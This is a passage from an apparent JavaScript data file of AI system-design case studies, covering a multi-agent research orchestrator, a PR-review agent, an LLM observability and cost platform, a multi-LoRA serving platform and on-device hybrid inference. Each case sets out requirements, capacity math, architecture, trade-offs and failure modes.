                rationale: "Live APIs change data daily (flaky tests) and risk mutating real customer records during red-team tests."
            }
        ],
        technicalTerms: [
            { term: "LLM-as-a-Judge", plain: "A calibrated stronger LLM scoring outputs against strict rubrics at scale." },
            { term: "Position Bias", plain: "Tendency of judge LLMs to favor whichever option appears first in an A/B comparison." },
            { term: "Cohen's Kappa", plain: "Statistic measuring how closely an automated judge agrees with human labelers beyond random chance." }
        ],
        failureModes: [
            {
                failure: "Judge Self-Preference & Calibration Drift",
                impact: "Judge gives inflated scores to verbose fluff from its own model family while humans hate the answers.",
                recovery: "Re-calibrate automated judges monthly against 100 blind human-labeled traces; require Cohen's Kappa >= 0.80 and penalize unnecessary verbosity in the rubric."
            },
            {
                failure: "Dataset Overfitting ('Teaching to the Test')",
                impact: "CI shows 99% pass rate, yet production thumbs-down climbs because users ask novel queries.",
                recovery: "Maintain a hidden Holdout Test Set refreshed monthly from recent production failures that engineers cannot inspect directly while prompt-tuning."
            },
            {
                failure: "CI Eval burst exhausts production LLM provider quota",
                impact: "Merging 5 PRs simultaneously causes customer HTTP 429 outages.",
                recovery: "Enforce separate vendor org/project keys and hard gateway priority tiers (P0 Prod always preempts P2 Eval)."
            }
        ]
    },

    /* ========================================================================
       CASE 11: Deep Research / Multi-Agent Workflow Orchestrator
    ======================================================================== */
    {
        id: "case-11-deep-research",
        number: "CASE 11",
        title: "Deep Research / Multi-Agent Workflow Orchestrator",
        tags: ["Agents", "RAG", "LLD"],
        tagline:
            "Long-running asynchronous DAG orchestrator that decomposes open-ended research briefs into parallel specialist sub-agents with strict token/dollar caps, source verification, and cited report synthesis.",
        keyMetrics: [
            { label: "Run Duration", value: "2–6 min Async DAG" },
            { label: "Parallelism", value: "Up to 8 Sub-Agents" },
            { label: "Hard Budget Cap", value: "$1.50 / 250k Tokens" },
            { label: "Checkpoint", value: "Durable Step Replay" }
        ],
        functionalReqs: [
            "Accept complex research questions (market sizing, competitive diligence, technical literature reviews) and optionally ask 2–3 clarifying questions upfront.",
            "Decompose the brief into an explicit research plan of independent sub-questions executed concurrently by Web, Internal RAG, and Financial/Code sub-agents.",
            "Stream live progress events ('Searching SEC filings...', 'Cross-checking 14 sources...') and allow pause/cancel/resume.",
            "Synthesize an executive report with inline verifiable citations and run an independent Fact-Checker pass before delivery."
        ],
        nonFunctionalReqs: [
            "Crash resilience: a 5-minute run must survive worker pod restarts without losing completed sub-agent work.",
            "Strict cost governance: hard per-run budget cap across the entire sub-agent tree (parent + all spawned children).",
            "Deduplicated web/document fetching so parallel sub-agents don't scrape or pay for the exact same URL twice."
        ],
        capacityMath:
            `1. Per-Research-Job Token & Cost Budget:
   - Planner (Frontier): 1 call × (3k in, 1k out) ≈ $0.035.
   - 6 Parallel Sub-Agents (Balanced Mid-Tier, avg 3 iterations each = 18 calls):
     18 × (8k in @ 40% cache + 1.2k out) = 144k in + 21.6k out ≈ $0.27.
   - Synthesizer + Fact Verifier (Frontier): 2 calls × (35k in, 5k out) ≈ $0.55.
   - Web Search API + Scraping (25 queries + 40 page fetches) ≈ $0.10.
   - Total Cost per Deep Research Report ≈ $0.95 (Hard kill ceiling = $1.50).
2. Concurrency Sizing (15,000 reports/day, avg 3.5 min wall time):
   - Avg concurrent workflows = (15,000 / 86,400) × 210s ≈ 36 concurrent jobs; Peak (5×) ≈ 180 jobs (~900 active sub-agent tasks).
   - Backed by Temporal / Durable Execution engine so zero state lives solely in RAM.`,
        hldFlow: [
            "User submits research query -> Async Job API returns `job_id` immediately and opens SSE progress stream backed by Redis Streams.",
            "Lead Planner (Frontier model) generates a structured JSON DAG of 4–8 orthogonal sub-questions + target source types (web, PDFs, internal KB) and persists the plan to Temporal/Postgres.",
            "Orchestrator allocates a hierarchical Token & Dollar Budget Pool (`remaining_micro_usd = 1,500,000`) shared atomically in Redis across all spawned sub-agents.",
            "Sub-Agents execute in parallel inside isolated contexts (preventing cross-agent context pollution!), invoking Search/Fetch tools through a shared URL-deduplicating Scrape Cache. Each sub-agent distills raw pages into compact structured Evidence Cards (`claim`, `quote`, `url`, `date`, `confidence`).",
            "Gap-Analysis Checkpoint: Lead Planner inspects collected Evidence Cards; if critical contradictions or missing numbers remain AND budget allows, spawns max 1 targeted Follow-Up Round (2–3 sub-agents).",
            "Synthesizer writes the cohesive report strictly referencing Evidence Card IDs; Independent Verifier sub-agent checks every numeric claim and citation URL before marking the job `COMPLETED`."
        ],
        lld: {
            entities:
                `research_jobs (job_id UUID PK, user_id UUID, status ENUM, plan_dag JSONB, budget_cap_micro_usd BIGINT, spent_micro_usd BIGINT, final_report_md TEXT)
subagent_tasks (task_id UUID PK, job_id UUID, question TEXT, status ENUM, iteration INT, evidence_cards JSONB, cost_micro_usd BIGINT)
url_scrape_cache (url_sha256 TEXT PK, clean_markdown TEXT, fetched_at TIMESTAMPTZ, ttl_hours INT)`,
            stateMachine:
                "PLANNING -> FAN_OUT_ROUND_1 -> GAP_ANALYSIS -> (OPTIONAL_ROUND_2) -> SYNTHESIZING -> VERIFYING_CITATIONS -> COMPLETED | PARTIAL_BUDGET_REACHED | CANCELLED.",
            concurrency:
                "Atomic Redis `DECRBY` on `budget:{job_id}` before every sub-agent LLM call guarantees parallel sub-agents cannot collectively overrun the dollar ceiling; URL fetch uses Redis single-flight lock so 4 agents requesting the same PDF scrape it once.",
            apiAndToolContracts:
                `Evidence Card Handoff Contract (keeps Synthesizer context clean & under 35k tokens):
{
  "card_id": "EV-14",
  "subtask": "Q3 EV charging tariff rates in AP",
  "claim": "DISCOM commercial EV tariff set at INR 6.70/kWh with zero demand charge for LT stations.",
  "verbatim_quote": "Tariff for EV charging stations shall be Rs. 6.70 per unit...",
  "source_url": "https://aperc.gov.in/tariff-order-2026.pdf",
  "published_date": "2026-04-01"
}`
        },
        tradeOffs: [
            {
                decision: "Sub-Agent Communication Payload",
                chosen: "Compact structured Evidence Cards (quotes + URLs)",
                rejected: "Passing all raw scraped HTML/PDFs from 6 sub-agents into the Synthesizer",
                rationale: "Raw scrapes exceed 400k tokens and cause severe Context Rot; Evidence Cards compress 20× while preserving verbatim quotes for citation accuracy."
            },
            {
                decision: "Workflow Execution Runtime",
                chosen: "Durable Workflow Engine (Temporal / DB-checkpointed DAG)",
                rejected: "In-memory `Promise.all()` inside a stateless web pod",
                rationale: "A 5-minute multi-agent job will frequently overlap Kubernetes rollouts or transient 429s; durable checkpoints resume from the exact failed subtask."
            }
        ],
        technicalTerms: [
            { term: "Planner-Executor Pattern", plain: "One planner splits a big task into parallel independent subtasks run by worker agents." },
            { term: "Single-Flight Lock", plain: "Deduplicating concurrent requests for the same URL/resource so only one worker fetches it." },
            { term: "Context Isolation", plain: "Giving each sub-agent its own clean prompt window so unrelated searches don't distract it." }
        ],
        failureModes: [
            {
                failure: "Recursive sub-agent spawning / rabbit-hole research burns $20 on one query",
                impact: "Runaway bill and 25-minute hanging workflow.",
                recovery: "Disable arbitrary nested spawning (max depth = 1: Planner -> Workers), enforce max 2 research rounds, and hard-stop cleanly into Synthesis with collected evidence if atomic Redis budget reaches 85%."
            },
            {
                failure: "Paywalled or bot-blocked sites return empty 'Please enable JavaScript' pages",
                impact: "Sub-agent wastes 4 loops trying to extract numbers from a CAPTCHA page.",
                recovery: "Scraper service checks minimum readable text density + HTTP status; marks blocked domains immediately so sub-agent pivots to alternate sources."
            },
            {
                failure: "Conflicting figures across a 2023 blog post and a 2026 official filing",
                impact: "Synthesizer averages or picks the stale blog post.",
                recovery: "Require `published_date` and source authority tier on every Evidence Card; Verifier prompt explicitly prioritizes primary recent filings and notes discrepancies."
            }
        ]
    },

    /* ========================================================================
       CASE 12: Code & Pull-Request Review Agent
    ======================================================================== */
    {
        id: "case-12-pr-review-agent",
        number: "CASE 12",
        title: "Code & Pull-Request Review Agent",
        tags: ["Agents", "LLD", "Safety & Evals"],
        tagline:
            "GitHub/GitLab CI webhook agent combining deterministic static analysis (Semgrep/linters) with AST-aware diff chunking, repo-context lookup, and a Critique-Filter stage that suppresses noisy nitpicks.",
        keyMetrics: [
            { label: "Review SLA", value: "p95 < 45 sec / PR" },
            { label: "Noise Cap", value: "Max 6 High-Signal Comments" },
            { label: "Acceptance Rate", value: ">= 60% Dev Actioned" },
            { label: "Cost / PR", value: "~$0.04 Blended" }
        ],
        functionalReqs: [
            "Trigger automatically on PR open / new commit push via GitHub/GitLab webhook (idempotent per commit SHA).",
            "Inspect only meaningful code changes (skip lockfiles, generated code, minified bundles) while fetching surrounding definitions/callers via AST.",
            "Combine deterministic SAST/linter findings (security, null safety, SQLi) with LLM architectural/logic bug detection (race conditions, off-by-one, missing idempotency, resource leaks).",
            "Post inline diff comments with one-click 'Suggested Change' blocks and learn from developer thumbs-down/dismissals."
        ],
        nonFunctionalReqs: [
            "Developer trust is everything: false-positive / nitpick rate must stay low (<20% dismissed) or engineers will mute the bot within a week.",
            "p95 review posted within 45 seconds for standard PRs (<1,000 changed lines).",
            "Zero source code retention on third-party inference providers; respect repo branch permissions."
        ],
        capacityMath:
            `1. PR Traffic (2,000 enterprise engineers × 2.5 PR commits/day = 5,000 reviews/day):
   - Peak push hours (e.g., before sprint freeze, 6× avg) ≈ 0.35 PRs/sec (~20 PRs/min).
2. Per-PR Token Budget (avg 12 changed files, 350 diff lines after filtering lockfiles):
   - Group into 2–3 logical AST hunks (not 12 separate isolated file calls).
   - Stage 1 Review (Mid/Frontier): ~10k input tokens (diff + enclosing functions + repo conventions) + 1.2k output JSON findings.
   - Stage 2 Skeptic/Filter Pass (Fast/Mid): ~2.5k input + 400 output (drops low-confidence style nits).
   - Cost per PR ≈ $0.03–$0.06 (~$6k/mo for 2,000 engineers).`,
        hldFlow: [
            "Git Webhook arrives -> Verify HMAC signature -> Deduplicate on `(repo_id, pr_number, head_commit_sha)` and enqueue to async Worker Queue (canceling any older in-flight run for an obsolete commit on the same PR).",
            "Diff Pre-Processor filters ignored paths (`package-lock.json`, `*.min.js`, snapshots), parses changed files with Tree-sitter AST, and fetches full enclosing functions + changed interface callers + repo `REVIEW_RULES.md`.",
            "Deterministic Pass runs fast static analyzers (Semgrep security rules, typechecker diff) in parallel—ensuring the LLM never wastes tokens pointing out formatting or missing semicolons.",
            "LLM Bug-Hunter analyzes logical diff groups (e.g., API handler + DB migration together) with Structured Outputs emitting candidate findings with exact `(file, line_start, line_end, severity, bug_category, explanation, patch)`.",
            "Skeptic / False-Positive Suppressor (second lightweight pass + rule filters) challenges every candidate finding: 'Is this actually reachable? Is it already guarded by caller? Is it just stylistic preference?' Drops any finding below confidence 0.80 and caps total inline comments at 6.",
            "GitHub/GitLab API Publisher maps line numbers to exact diff hunk positions, posts clean inline comments + concise PR summary, and tracks developer reactions (`resolved`, `thumbs_down`, `ignored`) for weekly prompt calibration."
        ],
        lld: {
            entities:
                `pr_reviews (review_id UUID PK, repo_id TEXT, pr_num INT, commit_sha TEXT, status ENUM, comments_posted INT, cost_micro_usd BIGINT)
review_findings (finding_id UUID PK, review_id UUID, file_path TEXT, diff_line INT, severity ENUM, confidence FLOAT, suppressed BOOL, dev_feedback ENUM('ACCEPTED','DISMISSED','NONE'))`,
            stateMachine:
                "WEBHOOK_VERIFIED -> FETCHING_AST_CONTEXT -> STATIC_ANALYSIS -> LLM_CRITIQUE -> SKEPTIC_FILTER -> POSTED | SUPERSEDED_BY_NEW_COMMIT.",
            concurrency:
                "Distributed lock keyed by `(repo_id, pr_num)` with latest `commit_sha`: if a developer pushes 3 commits in 20 seconds, debounce 10s and abort obsolete SHA jobs so the PR isn't flooded with duplicate comments.",
            apiAndToolContracts:
                `Finding Contract & Line-Anchor Verification:
{
  "file": "src/payments/refund.ts",
  "line": 84,
  "severity": "HIGH",
  "category": "CONCURRENCY_RACE",
  "confidence": 0.91,
  "issue": "Balance check and debit occur outside DB transaction; concurrent requests can double-refund.",
  "suggested_diff": "await db.transaction(async (tx) => { ... SELECT FOR UPDATE ... })"
}
// Guard: Verify 'line: 84' exists inside the actual PR diff hunk before posting; never post broken line anchors.`
        },
        tradeOffs: [
            {
                decision: "Two-Stage Critique + Skeptic Filter vs. Single Prompt",
                chosen: "Generator + Skeptic False-Positive Filter",
                rejected: "Posting every raw finding from a single review prompt",
                rationale: "Single prompts over-comment (15+ nits per PR) causing alert fatigue; a dedicated Skeptic filter cuts noise by 65% while keeping >90% of real production bugs."
            },
            {
                decision: "Diff Grouping",
                chosen: "Cross-file logical grouping with enclosing AST functions",
                rejected: "Reviewing raw `git diff` +/-3 context lines per file independently",
                rationale: "Without enclosing function bodies and caller signatures, LLMs constantly flag false bugs like 'variable might be null' when line 12 already checked it."
            }
        ],
        technicalTerms: [
            { term: "SAST (Semgrep)", plain: "Deterministic static security/code pattern scanner that catches known bug patterns at zero token cost." },
            { term: "False-Positive Suppression", plain: "Second verification filter that discards noisy, unreachable, or purely stylistic AI comments." },
            { term: "Diff Hunk Anchoring", plain: "Mapping AI comment line numbers strictly to valid changed lines in the Git unified diff." }
        ],
        failureModes: [
            {
                failure: "Massive 4,000-line migration or refactor PR overflows context window",
                impact: "Review crashes or silently truncates the one security-critical file at the bottom.",
                recovery: "Rank files by risk weight (auth/payments/SQL/infra first, tests/docs last), cap analysis at top 25 riskiest hunks, and explicitly note skipped files in the PR summary."
            },
            {
                failure: "Bot re-posts identical comments on every force-push or rebase",
                impact: "Engineers furiously disable the integration.",
                recovery: "Store `(pr_num, file_path, issue_fingerprint_hash)` of prior comments and dismissed findings; never re-post a finding previously marked dismissed or already open."
            },
            {
                failure: "Hallucinated line numbers cause GitHub API `422 Unprocessable Entity`",
                impact: "Entire batch review fails to post.",
                recovery: "Match `code_snippet` fuzzily against actual diff hunk lines before calling GitHub API; downgrade unanchorable findings to top-level PR summary."
            }
        ]
    },

    /* ========================================================================
       CASE 13: AI Observability, Telemetry & Token-Cost Analytics Platform
    ======================================================================== */
    {
        id: "case-13-observability-finops",
        number: "CASE 13",
        title: "AI Observability, Telemetry & Token-Cost Analytics Platform",
        tags: ["Infra & Cost", "LLD", "Safety & Evals"],
        tagline:
            "High-throughput OpenTelemetry GenAI ingestion platform storing hierarchical traces, hybrid Blob+ClickHouse payloads, real-time tenant FinOps attribution, latency percentiles, and quality/cost anomaly alerts.",
        keyMetrics: [
            { label: "Ingestion Rate", value: "50k Spans / Sec" },
            { label: "Dashboard Query", value: "p95 < 400 ms (30d)" },
            { label: "Storage Split", value: "ClickHouse + S3 Blobs" },
            { label: "Burn Alert SLA", value: "< 60s Anomaly Detect" }
        ],
        functionalReqs: [
            "Ingest OpenTelemetry GenAI spans (`llm`, `retrieval`, `rerank`, `tool`, `guardrail`) via zero-overhead async SDKs across Python/TS/Go.",
            "Render full hierarchical trace waterfalls showing TTFT, TPOT, retrieved chunks, prompt template diff, and exact micro-dollar cost per span.",
            "Provide real-time multi-tenant FinOps dashboards: spend by tenant/feature/model, cache-hit ROI, p50/p95/p99 TTFT, and Cost per Successful Task.",
            "Trigger automated budget alerts and webhook kill-switches on spend or error anomalies."
        ],
        nonFunctionalReqs: [
            "SDK overhead on customer app critical path < 1ms (strictly async background batch flush; drop spans cleanly if collector unreachable—never crash host app!).",
            "Support 50,000 spans/sec sustained ingestion with 90-day hot analytics retention and 1-year cold archive.",
            "PII scrubbing at ingestion edge so compliance teams can query metrics without exposing raw user conversations."
        ],
        capacityMath:
            `1. Ingestion & Storage Math (50,000 spans/sec ≈ 4.32B spans/day):
   - Metadata columns per span (trace_id, tenant_id, model, tokens, latency, cost, status) ≈ 180 bytes compressed in ClickHouse:
     4.32B × 180 bytes ≈ 778 GB/day -> 90 days ≈ 70 TB compressed ClickHouse storage (sharded across 8 NVMe nodes).
   - Full raw prompt/completion JSON payloads average 8 KB uncompressed (~1.8 KB Zstd compressed):
     If stored directly in ClickHouse -> 7.8 TB/day (way too expensive and slows OLAP scans!).
     Instead, write compressed payload batches to S3/GCS Parquet/Object Blobs referenced by (blob_uri, byte_offset) -> ~$160/day S3 cost!
2. Query Speedup:
   - Pre-aggregated ClickHouse Materialized Views roll up 1-minute buckets by (tenant_id, model_id, prompt_ver) -> 30-day FinOps dashboard loads in ~120ms.`,
        hldFlow: [
            "App SDK wraps LLM/RAG/Tool calls using non-blocking OpenTelemetry spans, buffers batches in ring memory (max 512 spans or 2s), and flushes compressed Protobuf over HTTP/2 to Collector Edge.",
            "Ingestion Edge validates API key, applies optional regex PII redaction, and publishes raw spans to partitioned Kafka topic (`ai-spans-raw`).",
            "Dual Stream Consumers split heavy data from fast metadata: (a) Blob Writer packs full prompt/response bodies into Zstd-compressed S3 objects and returns compact `blob_ref`; (b) Enricher joins span `model_id` with versioned Pricing Table to compute exact `cost_micro_usd`.",
            "ClickHouse Writer batch-inserts enriched lightweight metadata rows (10k rows/insert to avoid Too-Many-Parts errors); Materialized Views continuously update 1m/1h rollups for latency quantiles (`quantileTDigest`) and tenant spend.",
            "Real-Time Anomaly Engine (Flink / streaming consumer) compares 5-minute sliding tenant spend and error rates against 7-day seasonal baselines -> fires Slack alerts or invokes LLM Gateway Kill-Switch API.",
            "Trace Explorer UI queries ClickHouse for search/filters and lazy-fetches full prompt text directly from S3 byte-range only when an engineer opens a specific trace."
        ],
        lld: {
            entities:
                `-- ClickHouse Primary Analytical Table (partitioned by day, ordered by tenant + time)
spans (tenant_id LowCardinality(String), ts DateTime64(3), trace_id UUID, span_id String, parent_span_id String,
       span_type Enum('llm','rag','tool','guardrail'), model_id LowCardinality(String), prompt_hash String,
       ttft_ms UInt32, duration_ms UInt32, in_tok UInt32, cached_tok UInt32, out_tok UInt32,
       cost_micro_usd UInt64, status_code UInt16, payload_s3_ref String)
ORDER BY (tenant_id, span_type, toStartOfHour(ts), trace_id)`,
            stateMachine:
                "Span Lifecycle: `EMITTED_SDK -> BUFFERED_KAFKA -> ENRICHED_PRICED -> BLOB_ARCHIVED + CLICKHOUSE_INDEXED -> EVALUATED_ONLINE`.",
            concurrency:
                "Idempotent deduplication via `ReplacingMergeTree` keyed on `(tenant_id, span_id)` handles Kafka at-least-once replays without double-counting tenant cost.",
            apiAndToolContracts:
                `Pricing Catalog Versioning (Critical so historical spend never shifts retroactively!):
{
  "model_id": "mid-70b-v2",
  "effective_from": "2026-08-01T00:00:00Z",
  "input_micro_usd_per_1m": 1500000,
  "cached_input_micro_usd_per_1m": 300000,
  "output_micro_usd_per_1m": 6000000
}`
        },
        tradeOffs: [
            {
                decision: "Prompt Payload Storage",
                chosen: "Hybrid: Lightweight numeric/tag metadata in ClickHouse + Compressed full text in S3",
                rejected: "Storing multi-kilobyte raw prompts inline in Postgres or ClickHouse hot columns",
                rationale: "Cuts analytical DB storage costs 10× and keeps p95 aggregation queries under 400ms while preserving 100% trace inspection on demand."
            },
            {
                decision: "Latency Percentiles at Scale",
                chosen: "Mergeable T-Digest sketches (`quantileTDigest`) in Materialized Views",
                rejected: "Computing exact `PERCENTILE_CONT` over billions of raw rows per dashboard load",
                rationale: "T-Digest sketches merge cleanly across hours/days in milliseconds with <1% error at p95/p99."
            }
        ],
        technicalTerms: [
            { term: "T-Digest", plain: "Compact probabilistic data structure allowing fast, mergeable p95/p99 latency calculations over billions of spans." },
            { term: "Materialized View", plain: "Incrementally updated pre-aggregated database table that makes dashboards load in milliseconds." },
            { term: "Ring Buffer Flush", plain: "Fixed-size in-memory SDK queue that drops telemetry cleanly under overload rather than crashing the host app." }
        ],
        failureModes: [
            {
                failure: "Observability collector outage backs up host app memory",
                impact: "Telemetry SDK causes production app OOM crash.",
                recovery: "SDK enforces strict bounded ring buffer (e.g., max 4 MB RAM) with drop-oldest policy and 2s async timeout—telemetry must NEVER degrade the serving path."
            },
            {
                failure: "High-cardinality `user_id` or raw prompt string placed in Prometheus/metric labels",
                impact: "Time-series DB explodes memory and crashes alerting.",
                recovery: "Keep Prometheus strictly for low-cardinality infra metrics (`model`, `region`, `status`); send high-cardinality `tenant_id`, `user_id`, and `trace_id` strictly to ClickHouse."
            },
            {
                failure: "Vendor price cut updates Pricing Table in-place without effective dates",
                impact: "Historical FinOps reports retroactively rewrite last quarter's spend.",
                recovery: "Stamp `cost_micro_usd` immutably at ingestion time using effective-dated pricing tables."
            }
        ]
    },

    /* ========================================================================
       CASE 14: LoRA Fine-Tuning & Adapter Serving Platform
    ======================================================================== */
    {
        id: "case-14-lora-platform",
        number: "CASE 14",
        title: "LoRA Fine-Tuning & Multi-Adapter Serving Platform",
        tags: ["Inference", "Infra & Cost", "Safety & Evals"],
        tagline:
            "Self-serve platform that validates curated training datasets, runs QLoRA/LoRA fine-tuning jobs, enforces automated safety/regression gates, and hot-swaps hundreds of tiny adapters onto one shared base GPU pool.",
        keyMetrics: [
            { label: "Adapter Size", value: "~120 MB (Rank r=16)" },
            { label: "Density", value: "100+ Adapters / 2× H100" },
            { label: "Swap Overhead", value: "< 5% Decode Latency" },
            { label: "Train Time", value: "15–45 min / 20k Rows" }
        ],
        functionalReqs: [
            "Allow teams/tenants to upload JSONL instruction/preference datasets with schema validation, deduplication, and PII/toxicity scrubbing.",
            "Orchestrate reproducible LoRA/QLoRA fine-tuning jobs with hyperparameter presets, loss curve tracking, and checkpoint lineage.",
            "Gate every trained adapter through automated task-accuracy + base-safety regression benchmarks before publishing to serving.",
            "Serve 100+ tenant/task adapters dynamically on top of a single frozen base model pool via `model: base-70b:adapter-v3`."
        ],
        nonFunctionalReqs: [
            "Strict tenant isolation: Tenant A's adapter weights and training data must never leak into Tenant B's inference batch or KV cache.",
            "Near-zero stranded GPU cost: do NOT dedicate idle GPUs to low-traffic fine-tuned models.",
            "Instant adapter rollback (<10s) via immutable registry version aliases."
        ],
        capacityMath:
            `1. Memory Math for Multi-LoRA Serving (70B FP8 Base on 2× H100 80GB = 160 GB HBM):
   - Frozen Base Weights (FP8) + Runtime = ~75 GB HBM.
   - Single LoRA adapter (r=16 across Q/K/V/O + MLP projections, BF16) ≈ 120–180 MB.
   - Pin 16 hottest active adapters in GPU HBM = 16 × 160 MB = 2.56 GB HBM (<2% of GPU memory!).
   - Hold 200 warm adapters in Host CPU RAM (512 GB DDR5) = 32 GB RAM; cold adapters in S3/NVMe.
   - Remaining HBM for PagedAttention KV Cache = ~70 GB (virtually identical concurrency to base serving!).
2. PCIe Adapter Swap Latency:
   - PCIe Gen5 x16 (~50 GB/s effective) transfers a 160 MB LoRA adapter from Host RAM to GPU HBM in ~3.2 ms!
   - Cold S3 download -> NVMe -> GPU takes ~180–400 ms (first request cold start only).`,
        hldFlow: [
            "Data Prep Pipeline: User uploads JSONL -> Validator verifies chat format, runs MinHash near-dedup (removes memorization risks), strips PII/secrets, splits 90/10 train/eval, and versions immutable dataset snapshot in S3.",
            "Training Orchestrator schedules containerized PyTorch/Axolotl/Unsloth job on spot/preemptible A100/H100 training pool with checkpointing every 200 steps.",
            "Automated Gatekeeper: Upon training completion, loads candidate adapter on staging GPU and runs (a) Task Holdout Eval (did accuracy beat base model?), (b) Catastrophic Forgetting / General Reasoning check, and (c) Safety Refusal Red-Team suite.",
            "Model Registry signs passing adapter artifact (`safetensors` + SHA-256 + base_model_digest + tenant_id) and publishes `adapter_id:v4`.",
            "Inference Serving (vLLM / S-LoRA / Punica): Gateway uses Adapter-Affinity Consistent Hashing so requests for `adapter_42` land on GPU replicas where `adapter_42` is already pinned in HBM/Host RAM.",
            "Inside the GPU, continuous batching processes heterogeneous requests (Base + Adapter A + Adapter B) together using Segmented Gather Matrix Multiply (SGMV) kernels with strictly isolated per-tenant KV-prefix namespaces."
        ],
        lld: {
            entities:
                `datasets (dataset_id UUID PK, tenant_id UUID, row_count INT, dedup_sha256 TEXT, pii_clean BOOL, s3_uri TEXT)
training_jobs (job_id UUID PK, base_model_id TEXT, dataset_id UUID, lora_rank INT, status ENUM, eval_metrics JSONB, artifact_uri TEXT)
adapter_registry (adapter_id TEXT PK, tenant_id UUID, version INT, base_model_digest TEXT, safety_passed BOOL, active_alias BOOL)`,
            stateMachine:
                "Training: `DATA_VALIDATING -> QUEUED -> TRAINING -> CHECKPOINTED -> EVALUATING_SAFETY -> PUBLISHED | REJECTED_SAFETY`. Serving Adapter Cache: `COLD_S3 -> WARM_HOST_RAM -> HOT_GPU_HBM` (LRU eviction).",
            concurrency:
                "Adapter affinity routing prevents N replicas from simultaneously pulling the same cold adapter from S3; KV Prefix Cache keys MUST include `(tenant_id, adapter_id, adapter_version)` so two adapters never share KV tensors.",
            apiAndToolContracts:
                `Inference Request Targeting Fine-Tuned Adapter:
POST /v1/chat/completions
{ "model": "llama-70b-fp8:tenant_acme_sql_v4", "messages": [...] }
// Gateway enforces: assert(adapter_registry['tenant_acme_sql_v4'].tenant_id === request.jwt.tenant_id)`
        },
        tradeOffs: [
            {
                decision: "Fine-Tuning vs. RAG / Prompting",
                chosen: "LoRA only for style, strict domain schema, latency compression, or specialized syntax",
                rejected: "Fine-tuning to memorize rapidly changing enterprise knowledge",
                rationale: "RAG handles dynamic facts and ACLs cleanly; LoRA shines when distilling a 10k-token few-shot prompt into a fast 8B/70B model or teaching niche tool/SQL syntax."
            },
            {
                decision: "Serving Architecture",
                chosen: "Shared Frozen Base Model + Multi-LoRA SGMV Hot-Swapping",
                rejected: "Spinning up a dedicated 2× H100 deployment per customer model",
                rationale: "100 dedicated deployments = 200 mostly-idle GPUs (~$500k/mo); Multi-LoRA packs them onto 4–8 active GPUs (~$15k/mo)."
            }
        ],
        technicalTerms: [
            { term: "LoRA Adapter", plain: "Compact ~120 MB fine-tuned weight patch dynamically loaded onto a shared frozen base LLM." },
            { term: "SGMV Kernel", plain: "GPU kernel that applies different LoRA adapters to different requests inside the exact same batch." },
            { term: "Catastrophic Forgetting", plain: "When fine-tuning on narrow data erodes a model's general reasoning or built-in safety refusals." }
        ],
        failureModes: [
            {
                failure: "Fine-tuning accidentally degrades base safety alignment (even on benign data!)",
                impact: "Newly tuned customer adapter starts answering previously refused harmful prompts.",
                recovery: "Mix 5–10% general safety/alignment replay data into training jobs AND block publishing unless the post-train Safety Red-Team Gate passes >= 98%."
            },
            {
                failure: "Adapter thrashing under uniform random load balancing",
                impact: "50 different adapters hit the same GPU every second, saturating PCIe bus and spiking TPOT 3×.",
                recovery: "Route by `(adapter_id)` consistent hashing with bounded loads so each GPU replica caches a stable subset of hot adapters."
            },
            {
                failure: "Cross-adapter KV-cache key collision",
                impact: "User invoking Adapter B receives corrupted prefill activations computed under Adapter A.",
                recovery: "Namespace every PagedAttention prefix hash with `sha256(base_digest + adapter_id + adapter_version + token_ids)`."
            }
        ]
    },

    /* ========================================================================
       CASE 15: On-Device / Edge AI Inference & Hybrid Cloud Sync System
    ======================================================================== */
    {
        id: "case-15-edge-ai",
        number: "CASE 15",
        title: "On-Device / Edge AI Inference & Hybrid Cloud Sync System",
        tags: ["Inference", "Infra & Cost", "LLD"],
        tagline:
            "Privacy-first hybrid local/cloud assistant running quantized 3B–8B SLMs on mobile/laptop NPU/GPU for zero-cost offline tasks, escalating complex queries seamlessly to cloud frontier models.",
        keyMetrics: [
            { label: "Local Model", value: "3B–8B Q4_K_M (2–5 GB)" },
            { label: "Offline TTFT", value: "< 150 ms Zero-Network" },
            { label: "Cloud Offload", value: "65–80% Handled Local" },
            { label: "Thermal Guard", value: "Auto-Throttle > 42°C" }
        ],
        functionalReqs: [
            "Run core features (draft summarization, smart replies, private note RAG, voice transcription) 100% offline with zero data leaving the device.",
            "Intelligently escalate heavy multi-hop reasoning, massive context (>8k tokens), or live web lookups to cloud LLMs with explicit user privacy badge.",
            "Background delta-download and cryptographic verification of quantized model weights over Wi-Fi only.",
            "Synchronize encrypted conversation history and local embeddings across devices using conflict-free sync."
        ],
        nonFunctionalReqs: [
            "Strict hardware envelope: mobile phones <= 2.5 GB peak RAM / laptop unified memory <= 8–20 GB without triggering OS OOM kills or sustained fan/battery drain.",
            "Local decode speed >= 20 tokens/sec on Apple Silicon / Snapdragon NPU.",
            "Graceful degradation: if device battery < 15% or thermal state is 'serious', seamlessly route to cloud (if online) or compact 1.5B fallback."
        ],
        capacityMath:
            `1. On-Device Hardware Memory & Bandwidth Math:
   - Mobile Phone (8 GB RAM, ~3.2 GB app memory ceiling before iOS/Android jetsam OOM):
     3B parameter model quantized to 4-bit (Q4_K_M ≈ 0.55 bytes/param) = ~1.65 GB weights + 450 MB KV cache (4k ctx) + 300 MB runtime = ~2.4 GB total (safe!).
     Memory bandwidth (~50–68 GB/s LPDDR5X) -> 60 GB/s / 1.65 GB ≈ 30–35 tok/s!
   - Developer Laptop (e.g., 48 GB Unified Memory M4 Pro, ~273 GB/s bandwidth):
     MoE 26B Q4_K_M (~16 GB weights, only ~4B active params read per token ≈ 2.5 GB/step) -> fast >60 tok/s with low heat vs. dense 31B (~19 GB read/step -> ~12 tok/s + loud fans!).
2. Cloud Cost Savings at 1M Devices (20 requests/device/day = 20M req/day):
   - 75% handled locally at $0 API cost; only 25% (5M/day) escalate to cloud -> saves ~$180k–$400k/month in inference spend.`,
        hldFlow: [
            "Device Provisioning: App checks hardware capabilities (RAM, NPU/Metal/Vulkan, battery, thermal state) and downloads the matching signed GGUF/MLC/CoreML quantized bundle over Wi-Fi using resumable HTTP Range requests.",
            "Local-First Router inspects every user prompt on-device (<10ms): checks (1) Network offline? -> force local; (2) Privacy-locked vault? -> force local; (3) Device thermal/battery healthy? (4) Prompt complexity & token length <= local cap?",
            "Local Execution Path: Runs local quantized embedding model + embedded SQLite-vec/HNSW store for private notes -> executes local SLM via Metal/CoreML/llama.cpp with memory-mapped (`mmap`) weights and strict KV-cache cap.",
            "Hybrid Cloud Escalation Path: When complexity classifier or user clicks 'Deep Think' (or local confidence is low), client strips unnecessary private context, requests cloud LLM via standard SSE Gateway, and visibly labels the turn 'Cloud Assisted'.",
